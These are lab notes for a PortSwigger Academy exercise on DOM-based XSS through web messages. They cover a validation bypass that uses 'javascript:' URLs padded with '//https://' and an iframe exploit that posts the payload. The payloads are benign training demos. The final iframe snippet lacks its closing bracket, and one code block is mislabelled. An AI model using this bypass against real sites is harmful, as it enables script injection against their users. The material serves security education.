---
title: "DOM XSS via Web Messages and a JavaScript URL | PortSwigger"
description: >-
  DOM XSS via Web Messages and a JavaScript URL notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: code-branch
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# DOM XSS via Web Messages and a JavaScript URL

### DOM XSS Using Web Messages and a JavaScript URL

{% embed URL="https://portswigger.net/web-security/dom-based/controlling-the-web-message-source/lab-dom-XSS-using-web-messages-and-a-JavaScript-URL" %}

Lab demonstrating DOM vulnerability causing redirection/execution via `postMessage`. The goal: build an HTML page on the exploit server that sends a message to run `print()` in the target page.

```javascript
<script>
window.addEventListener('message', function(e) {
var url = e.data;
if (url.indexOf('http:') > -1 || url.indexOf('https:') > -1) {
    location.href = url;
    }
}, false);
</script>
```

The target page listens to posted messages and treats the received data as a URL. If the received string contains `HTTP:` or `https:`, the page redirects (`location.href`) to that value. The target side code is as follows:

```javascript
window.postMessage('https://jord4n.pro', '*');
```

successfully triggers a redirect to `https://jord4n.pro`.

<figure><img src="../../.gitbook/assets/image (3077).png" alt=""><figcaption></figcaption></figure>

### Contouring Validation

Validation only blocks strings that do not contain `HTTP:` or `https:` (checking via `indexOf`). The `indexOf > -1` logic is therefore abused by adding a `//https://...` portion after a `JavaScript:` scheme so that the condition is met while maintaining a URL starting with `JavaScript:`. For example:

```javascript
window.postMessage('javascript:alert(0)', '*');
```

* To open an alert:

```javascript
window.postMessage('javascript:alert(0)//https://google.com', '*');
```

<figure><img src="../../.gitbook/assets/image (3078).png" alt=""><figcaption></figcaption></figure>

* To call `print()`:

```javascript
window.postMessage('javascript:print()//https://google.com', '*');
```

The `//https://google.com` part is only used to satisfy the `indexOf('https:') > -1` condition.

<figure><img src="../../.gitbook/assets/image (3079).png" alt=""><figcaption></figcaption></figure>

#### Exploit Final

The attack page may include an iframe to the vulnerable page and, when loading, post the malicious message to embedded content. Example of implementation to be placed on the operating server:

{% code overflow="wrap" %}
```javascript
<iframe
  src="https://0a3c00e80375c1ca825c9cec00b50011.web-security-academy.net/"
  width="500"
  height="500"
 onload="this.contentWindow.postMessage('javascript:print()//https://google.com', '*'); "
</iframe>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (3080).png" alt=""><figcaption></figcaption></figure>
